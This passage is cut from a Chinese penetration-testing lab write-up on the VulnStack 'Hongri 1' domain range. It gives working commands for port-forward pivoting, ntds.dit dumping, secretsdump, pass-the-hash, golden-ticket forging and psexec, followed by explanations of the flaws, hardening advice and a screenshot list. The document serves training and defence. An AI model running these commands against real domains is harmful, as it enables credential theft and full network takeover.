sudo nohup socat TCP-LISTEN:445,bind=127.0.0.1,fork,reuseaddr TCP:192.168.211.131:4455 >/tmp/socat.log 2>&1 &
sudo nohup socat TCP-LISTEN:88,bind=127.0.0.1,fork,reuseaddr TCP:192.168.211.131:88   >/tmp/socat88.log 2>&1 &
echo "127.0.0.1 owa.god.org owa" | sudo tee -a /etc/hosts
```

### 4.4 NTDS 离线导出与解析

```cmd
:: DC 管理员 CMD
ntdsutil "activate instance ntds" "ifm" "create full C:\ntds" quit quit
mkdir C:\ntds_out
copy /y "C:\ntds\Active Directory\ntds.dit" C:\ntds_out\
copy /y "C:\ntds\registry\SYSTEM" C:\ntds_out\
copy /y "C:\ntds\registry\SECURITY" C:\ntds_out\
```

```bash
# Kali 下载
mkdir -p ~/ntds && cd ~/ntds
smbclient //127.0.0.1/C$ -U god/administrator
# 交互：cd ntds_out / get ntds.dit / get SYSTEM / get SECURITY / exit

# Kali 离线解析
cd ~/ntds
impacket-secretsdump -ntds ntds.dit -system SYSTEM local | tee ntds_hashes.txt
```

### 4.5 PtH、黄金票据与 psexec

```bash
# PtH
NT=$(grep -E '^Administrator:500' ntds_hashes.txt | cut -d: -f4)
smbclient -L //127.0.0.1 -U "god/administrator%$NT" --pw-nt-hash

# 域 SID
rpcclient -U 'god/administrator' 127.0.0.1 -c 'lsaquery'

# 黄金票据（位置参数 administrator = 新票据用户名）
impacket-ticketer -domain god.org \
  -domain-sid S-1-5-21-2952760202-1353902439-2381784089 \
  -nthash 58e91a5ac358d86513ab224312314061 \
  -user-id 500 administrator

klist -c administrator.ccache
export KRB5CCNAME=/home/kali/ntds/administrator.ccache

# Kerberos 访问 DC
impacket-smbclient -k -no-pass -dc-ip 127.0.0.1 god.org/administrator@owa.god.org
# 交互：shares / use C$ / ls / exit

# 黄金票据远程执行拿 SYSTEM
impacket-psexec -k -no-pass -dc-ip 127.0.0.1 god.org/administrator@owa.god.org
```

---

## 五、漏洞原理

1. **yxcms 后台弱口令 + 入口泄露**：前台公告直接暴露后台路径与默认口令，攻击者无需爆破即可登录后台。
2. **模板文件可写 PHP**：CMS 后台「模板管理」允许新建 `.php` 文件，且该目录可被 Web 直接访问，写入的 PHP 代码由 Apache/mod_php 解析执行，形成 webshell。
3. **Web 服务高权限**：phpStudy 注册的 Apache 服务以 `NT AUTHORITY\SYSTEM` 运行，webshell 继承该令牌，getshell 即系统权限，省去提权步骤。
4. **内网凭证复用与 SMB/WMI 横向**：Win7、Win2K3、DC 的本地/域管 `administrator` 密码相同，攻击者在 Win7 上用 `net use` 建立 IPC$ 会话后，可通过 SMB 访问 `C$`/`ADMIN$`，并通过 WMI（`Win32_Process.Create`）在远程主机以域管身份执行命令，结果经 SMB 重定向文件读回。
5. **多层端口转发突破隔离**：Win7 双网卡同时接入外网 NAT 与内网 host-only，`netsh portproxy` 把内网 DC 的 445/88 映射到 Win7 外网口高位端口；Kali 再用 `socat` 把本地 445/88 转发过去，使 impacket 等固定连接 445/88 的工具能经跳板访问 DC。
6. **NTDS.dit 离线解密**：域控的 `ntds.dit` 被 AD 服务锁定，在线 DRSUAPI/VSS 导出受限时，可用 `ntdsutil IFM` 生成一致性副本（含 `ntds.dit` 与 `SYSTEM`/`SECURITY` 配置单元）；离线状态下 `secretsdump` 利用 SYSTEM 中的 bootKey 解密 PEK，进而解出全部域账户 NTLM 哈希与 Kerberos 密钥。
7. **哈希传递（PtH）**：Windows SMB 认证可直接使用 NTLM 哈希而非明文密码，`smbclient --pw-nt-hash` 把哈希作为响应凭据，绕过明文密码获取。
8. **黄金票据（Golden Ticket）**：Kerberos 域控用 `krbtgt` 账户的密钥对 TGT 进行签名加密。攻击者拿到 `krbtgt` 的 NTLM/AES 密钥后，可离线伪造任意用户（如 `administrator`）的 TGT；DC 验证签名通过后即签发 TGS，攻击者可访问域内任意服务（C$、SYSVOL、psexec 等），且票据有效期可被设为极长（本次至 2036 年）。
9. **psexec 远程执行原理**：impacket-psexec 经 SMB 连接目标 `ADMIN$`，上传临时服务程序，通过 SCM（服务控制管理器）创建并启动服务，服务以 SYSTEM 身份运行 CMD，回显经命名管道返回；退出时自动删除服务与文件。

---

## 六、修复方案（防御建议）

1. **后台与数据库强口令**：yxcms 后台、phpMyAdmin、MySQL 一律使用强密码并定期更换，删除默认口令 `admin/123456`、`root/root`；后台入口避免在前台公告泄露。
2. **限制 CMS 模板写权限**：生产环境关闭后台模板/文件编辑功能，Web 目录与模板目录最小权限，禁止 Web 进程向可访问目录写入 `.php`；上传/模板目录禁止脚本执行。
3. **Web 服务降权运行**：Apache/PHP 以低权限服务账户运行，避免 `SYSTEM`；配合最小权限与文件系统 ACL，限制 webshell 落地后的横向能力。
4. **禁止凭证复用与最小权限**：域内主机使用独立本地管理员密码（可部署 LAPS），域管账户仅用于必要的域控管理，禁止在多台主机复用；日常运维使用最小权限域账户。
5. **加固 SMB 与 WMI**：禁用 SMBv1、启用 SMB 签名，限制 445/139 端口的来源访问；对 WMI 远程管理做防火墙与权限收敛，监控异常 `Win32_Process.Create` 与服务创建。
6. **保护 NTDS 与备份**：限制域控 `ntds.dit`、`SYSTEM`、`SECURITY` 及 IFM/备份文件的访问权限，备份加密并离线保存；监控 `ntdsutil`、VSS 卷影副本创建等敏感操作。
7. **轮换 krbtgt 密钥**：疑似失陷后，按规范**两次轮换 krbtgt 密码**（间隔复制周期），使旧黄金票据失效；启用 Kerberos 加固（AES、禁用 RC4）、监控异常 TGT/TGS 请求与超长有效期票据。
8. **网络分段与微隔离**：VMnet1/host-only 等内网段按业务隔离，限制 Win7 等边界机到 DC/Win2K3 的不必要 SMB/WMI 访问；边界机与域控之间仅开放必要端口。
9. **终端检测与响应**：部署 EDR/AV，监控 webshell 落地、`net use` 异常会话、`wmic`/`psexec`/`socat`/`portproxy` 等工具使用、远程服务创建与 `ntdsutil` 执行；开启安全日志与 Sysmon 采集。
10. **补丁与基线**：及时安装 Windows 与 CMS 补丁，关闭不必要服务（如 Win2K3 等老旧系统应下线或隔离），定期开展内网渗透演练与凭据审计。

---

## 七、总结

### 7.1 攻击链复盘

本次在标准隔离的本地靶场中，完整走通了「**外网 Web 入口 → 边界机 getshell → 内网侦察 → 凭证复用横向 → 多层转发 → NTDS 离线导出 → 哈希传递 → 黄金票据 → 域控 SYSTEM**」的经典域渗透链路：

- **入口**：yxcms 后台弱口令 + 模板写马，Win7 本机 SYSTEM；
- **横向**：明文域管凭证复用，经 SMB/WMI 拿下 Win2K3 与 DC 的命令执行；
- **通道**：`netsh portproxy` + `socat` 把隔离内网的 445/88 映射到 Kali；
- **凭据**：DC `ntdsutil IFM` 离线导出，`secretsdump` 解出全部哈希与 krbtgt 密钥；
- **提权到域控**：PtH 验证 → 伪造黄金票据 → Kerberos 访问 C$ → psexec 获得 DC SYSTEM。

### 7.2 踩坑速查表

| 现象 | 原因 | 解决 |
| ---- | ---- | ---- |
| `zsh: bad pattern: ^[[200~nmap` | 终端 bracketed-paste 控制符被当字符 | 重新手动输入或右键粘贴，避免整段带控制符粘贴 |
| chisel 报「不是有效的 Win32 应用程序」(错误 193) | chisel 1.12 新版 Go 程序不兼容 Win7 SP1 | 放弃 chisel，改用 netsh portproxy + socat |
| Win7 监听 445 后 `CONNECTION_RESET`/`No answer` | 与本机 lanmanserver 占用 445 冲突 | 改用高位端口 4455，Kali 侧 socat 转本地 445 |
| `Connection refused 127.0.0.1:445` | Kali socat 后台进程未启动 | 重新 `nohup socat ... &` 并 `ss -lntp` 确认 |
| `secretsdump.py: error: unrecognized arguments: -port` | impacket v0.14 dev 版无 `-port` 参数，固定 445 | 用 socat 把本地 445 转发到 Win7:4455 |
| 在线 DRSUAPI 失败、`-use-vss` 报 `Could not get a VSS` | 多层转发下 VSS/DRSUAPI 通道受限 | 改用 DC 本机 ntdsutil IFM 离线导出 |
| `impacket-ticketer` 报 `-hash/-sid expected one argument` | 新版参数名变更 | 用 `-domain-sid`/`-nthash`；位置参数是用户名 |
| `klist` 显示 principal 为 `golden.ccache@GOD.ORG` | 误把输出文件名当位置参数 | 位置参数填用户名 `administrator`，输出自动 `administrator.ccache` |
| `impacket-smbclient -ccache` 报 unrecognized | 该工具不支持 `-ccache` | 用 `export KRB5CCNAME=...` 环境变量 |
| `smbclient -k`/impacket 报 `KDC_ERR_PREAUTH_FAILED` 或找不到 KDC | 未配置 hosts/krb5，或 88 转发未通 | `/etc/hosts` 映射 `owa.god.org→127.0.0.1`，确认 socat 88 与 Win7 88 转发 |
| impacket-smbclient 进入 `#` 后 `ls` 报 `No share selected` | 交互模式需先选共享 | 先 `shares`，再 `use C$`，然后 `ls` |
| 跨天 Kali ping 旧 Win7 IP `Host Unreachable` | Win7 外网口 DHCP 漂移 | Win7 重新固定静态 `192.168.211.131` |
| psexec 开头 `Decoding error ... chcp ... -codec` | 中文 Win2008R2 输出 GBK，impacket 按 UTF-8 解码 | 无害；可加 `-codec gb2312` 或 `chcp 65001` |
| `zsh: corrupt history file /home/kali/.zsh_history` | 历史文件损坏 | 无害，可 `rm -f ~/.zsh_history` |

### 7.3 虚拟机保存与下次恢复

**当天收工（推荐挂起，最快）**：VMware 菜单 `VM → Power → Suspend` 依次挂起 DC、Win2K3、Win7、Kali，状态存盘；下次 `Resume` 即可，Kali 终端、socat 进程、`KRB5CCNAME` 一般仍在，恢复后 `nc -zv 192.168.211.131 4455` 核验。

**正常关机（最稳，尤其 DC）**：各 VM 内正常关机（DC 是域控，避免直接拔电），下次按 **DC → Win2K3 → Win7 → Kali** 顺序开机。

**关机后需重建的运行时状态**（Kali 若为关机而非挂起）：

```bash
# 1. 重建 socat 445/88
sudo nohup socat TCP-LISTEN:445,bind=127.0.0.1,fork,reuseaddr TCP:192.168.211.131:4455 >/tmp/socat.log 2>&1 &
sudo nohup socat TCP-LISTEN:88,bind=127.0.0.1,fork,reuseaddr TCP:192.168.211.131:88   >/tmp/socat88.log 2>&1 &

# 2. 新终端重新指定黄金票据
export KRB5CCNAME=/home/kali/ntds/administrator.ccache

# 3. 核验通道
nc -zv 192.168.211.131 4455
smbclient -L //127.0.0.1 -U god/administrator
```

Win7 侧核验（规则持久化在注册表，重启仍在）：

```cmd
netsh interface portproxy show all
ipconfig
```

**关机不丢的成果**：Kali `~/ntds/`（`ntds.dit`、`SYSTEM`、`SECURITY`、`ntds_hashes.txt`、`administrator.ccache`）、Win7 webshell `shell.php`、Win7 portproxy 与防火墙规则、Win7 静态外网 IP、DC `C:\ntds_out\` 三文件，均保存在虚拟磁盘中。

### 7.4 参考资料

- 启元 VulnStack 靶场：`http://vulnstack.qiyuanxuetang.net/vuln/detail/2/`
- Impacket 官方仓库：`https://github.com/fortra/impacket`
- 黄金票据原理：Kerberos TGT 与 `krbtgt` 密钥签名机制
- 本文所有操作仅用于本人授权的本地靶场学习与 CTF/安全实验，请遵守法律法规。

---

> 📷 **配图与归档说明**：本文已插入 13 张脱敏精选截图（存放于 `/assets/images/hongri1/`）。含明文域管密码的横向命令行截图未放入公开仓库，完整 76 张过程截图已在本地 `红日1截图归档/raw/` 备份；若后续要公开阶段 5 横向截图，请先对密码区域打码。

---

## 附录：完整过程截图归档（共 76 张，按时间顺序）

> 以下为本次复现保存的全部 76 张截图（存放于 /assets/images/hongri1/all/），按拍摄时间顺序排列，覆盖外网侦察、yxcms 后台 getshell、Win7 内网侦察、Win2K3/DC 横向、代理转发排错、NTDS 离线导出、哈希解析、PtH/黄金票据与 psexec 拿下 DC SYSTEM 全流程。**含明文域管密码的命令行截图已做打码处理**；未脱敏原图仅保存在本地仓库外归档，未提交公开仓库。

**shot-01** · 2026-12-03 19:04

![shot-01](/assets/images/hongri1/all/shot-01.png)

**shot-02** · 2026-12-03 19:31

![shot-02](/assets/images/hongri1/all/shot-02.png)

**shot-03** · 2026-12-03 19:35

![shot-03](/assets/images/hongri1/all/shot-03.png)

**shot-04** · 2026-12-03 19:40

![shot-04](/assets/images/hongri1/all/shot-04.png)

**shot-05** · 2026-12-03 19:41

![shot-05](/assets/images/hongri1/all/shot-05.png)

**shot-06** · 2026-12-03 19:41

![shot-06](/assets/images/hongri1/all/shot-06.png)

**shot-07** · 2026-12-03 19:48

![shot-07](/assets/images/hongri1/all/shot-07.png)

**shot-08** · 2026-12-03 19:54

![shot-08](/assets/images/hongri1/all/shot-08.png)

**shot-09** · 2026-12-03 19:55

![shot-09](/assets/images/hongri1/all/shot-09.png)

**shot-10** · 2026-12-03 19:59

![shot-10](/assets/images/hongri1/all/shot-10.png)

**shot-11** · 2026-12-03 20:00

![shot-11](/assets/images/hongri1/all/shot-11.png)

**shot-12** · 2026-12-03 20:05

![shot-12](/assets/images/hongri1/all/shot-12.png)

**shot-13** · 2026-12-03 20:13

![shot-13](/assets/images/hongri1/all/shot-13.png)

**shot-14** · 2026-12-03 20:21

![shot-14](/assets/images/hongri1/all/shot-14.png)

**shot-15** · 2026-12-03 20:21

![shot-15](/assets/images/hongri1/all/shot-15.png)

**shot-16** · 2026-12-03 20:25

![shot-16](/assets/images/hongri1/all/shot-16.png)

**shot-17** · 2026-12-03 20:26

![shot-17](/assets/images/hongri1/all/shot-17.png)

**shot-18** · 2026-12-03 20:28

![shot-18](/assets/images/hongri1/all/shot-18.png)

**shot-19** · 2026-12-03 20:36

![shot-19](/assets/images/hongri1/all/shot-19.png)

**shot-20** · 2026-12-03 20:40

![shot-20](/assets/images/hongri1/all/shot-20.png)

**shot-21** · 2026-12-03 21:02

![shot-21](/assets/images/hongri1/all/shot-21.png)

**shot-22** · 2026-12-03 21:07

![shot-22](/assets/images/hongri1/all/shot-22.png)

**shot-23** · 2026-12-03 21:18

![shot-23](/assets/images/hongri1/all/shot-23.png)

**shot-24** · 2026-12-03 22:18

![shot-24](/assets/images/hongri1/all/shot-24.png)

**shot-25** · 2026-12-03 22:23

![shot-25](/assets/images/hongri1/all/shot-25.png)

**shot-26** · 2026-12-03 22:25

![shot-26](/assets/images/hongri1/all/shot-26.png)

**shot-27** · 2026-12-03 22:28

![shot-27](/assets/images/hongri1/all/shot-27.png)

**shot-28** · 2026-12-03 22:42

![shot-28](/assets/images/hongri1/all/shot-28.png)

**shot-29** · 2026-12-03 22:52

![shot-29](/assets/images/hongri1/all/shot-29.png)

**shot-30** · 2026-12-03 22:52

![shot-30](/assets/images/hongri1/all/shot-30.png)

**shot-31** · 2026-12-03 22:52

![shot-31](/assets/images/hongri1/all/shot-31.png)

**shot-32** · 2026-12-03 23:01

![shot-32](/assets/images/hongri1/all/shot-32.png)

**shot-33** · 2026-12-03 23:05

![shot-33](/assets/images/hongri1/all/shot-33.png)

**shot-34** · 2026-12-03 23:11

![shot-34](/assets/images/hongri1/all/shot-34.png)

**shot-35** · 2026-12-03 23:16

![shot-35](/assets/images/hongri1/all/shot-35.png)

**shot-36** · 2026-12-03 23:16

![shot-36](/assets/images/hongri1/all/shot-36.png)

**shot-37** · 2026-12-03 23:21

![shot-37](/assets/images/hongri1/all/shot-37.png)

**shot-38** · 2026-12-03 23:32

![shot-38](/assets/images/hongri1/all/shot-38.png)

**shot-39** · 2026-12-03 23:40

![shot-39](/assets/images/hongri1/all/shot-39.png)

**shot-40** · 2026-12-03 23:40

![shot-40](/assets/images/hongri1/all/shot-40.png)

**shot-41** · 2026-12-03 23:46

![shot-41](/assets/images/hongri1/all/shot-41.png)

**shot-42** · 2026-12-03 23:50

![shot-42](/assets/images/hongri1/all/shot-42.png)

**shot-43** · 2026-12-03 23:53

![shot-43](/assets/images/hongri1/all/shot-43.png)

**shot-44** · 2026-12-03 23:55

![shot-44](/assets/images/hongri1/all/shot-44.png)

**shot-45** · 2026-12-03 23:57

![shot-45](/assets/images/hongri1/all/shot-45.png)

**shot-46** · 2026-12-04 00:00

![shot-46](/assets/images/hongri1/all/shot-46.png)

**shot-47** · 2026-12-04 00:06

![shot-47](/assets/images/hongri1/all/shot-47.png)

**shot-48** · 2026-12-04 00:06

![shot-48](/assets/images/hongri1/all/shot-48.png)

**shot-49** · 2026-12-04 00:07

![shot-49](/assets/images/hongri1/all/shot-49.png)

**shot-50** · 2026-12-04 00:11

![shot-50](/assets/images/hongri1/all/shot-50.png)

**shot-51** · 2026-12-04 00:18

![shot-51](/assets/images/hongri1/all/shot-51.png)

**shot-52** · 2026-12-04 00:21

![shot-52](/assets/images/hongri1/all/shot-52.png)

**shot-53** · 2026-12-04 00:23

![shot-53](/assets/images/hongri1/all/shot-53.png)

**shot-54** · 2026-12-04 00:23

![shot-54](/assets/images/hongri1/all/shot-54.png)

**shot-55** · 2026-12-04 00:27

![shot-55](/assets/images/hongri1/all/shot-55.png)

**shot-56** · 2026-12-04 00:28

![shot-56](/assets/images/hongri1/all/shot-56.png)

**shot-57** · 2026-12-04 00:31

![shot-57](/assets/images/hongri1/all/shot-57.png)

**shot-58** · 2026-12-04 00:34

![shot-58](/assets/images/hongri1/all/shot-58.png)

**shot-59** · 2026-12-04 00:35

![shot-59](/assets/images/hongri1/all/shot-59.png)

**shot-60** · 2026-12-04 18:59

![shot-60](/assets/images/hongri1/all/shot-60.png)

**shot-61** · 2026-12-04 18:59

![shot-61](/assets/images/hongri1/all/shot-61.png)

**shot-62** · 2026-12-04 19:06

![shot-62](/assets/images/hongri1/all/shot-62.png)

**shot-63** · 2026-12-04 19:06

![shot-63](/assets/images/hongri1/all/shot-63.png)

**shot-64** · 2026-12-04 19:16

![shot-64](/assets/images/hongri1/all/shot-64.png)

**shot-65** · 2026-12-04 19:16

![shot-65](/assets/images/hongri1/all/shot-65.png)

**shot-66** · 2026-12-04 19:16

![shot-66](/assets/images/hongri1/all/shot-66.png)

**shot-67** · 2026-12-04 19:24

![shot-67](/assets/images/hongri1/all/shot-67.png)

**shot-68** · 2026-12-04 19:25

![shot-68](/assets/images/hongri1/all/shot-68.png)

**shot-69** · 2026-12-04 19:32

![shot-69](/assets/images/hongri1/all/shot-69.png)

**shot-70** · 2026-12-04 19:32

![shot-70](/assets/images/hongri1/all/shot-70.png)

**shot-71** · 2026-12-04 19:35

![shot-71](/assets/images/hongri1/all/shot-71.png)

**shot-72** · 2026-12-04 19:38

![shot-72](/assets/images/hongri1/all/shot-72.png)

**shot-73** · 2026-12-04 19:42

![shot-73](/assets/images/hongri1/all/shot-73.png)

**shot-74** · 2026-12-04 19:45

![shot-74](/assets/images/hongri1/all/shot-74.png)

**shot-75** · 2026-12-04 19:49

![shot-75](/assets/images/hongri1/all/shot-75.png)

**shot-76** · 2026-12-04 20:13

![shot-76](/assets/images/hongri1/all/shot-76.png)



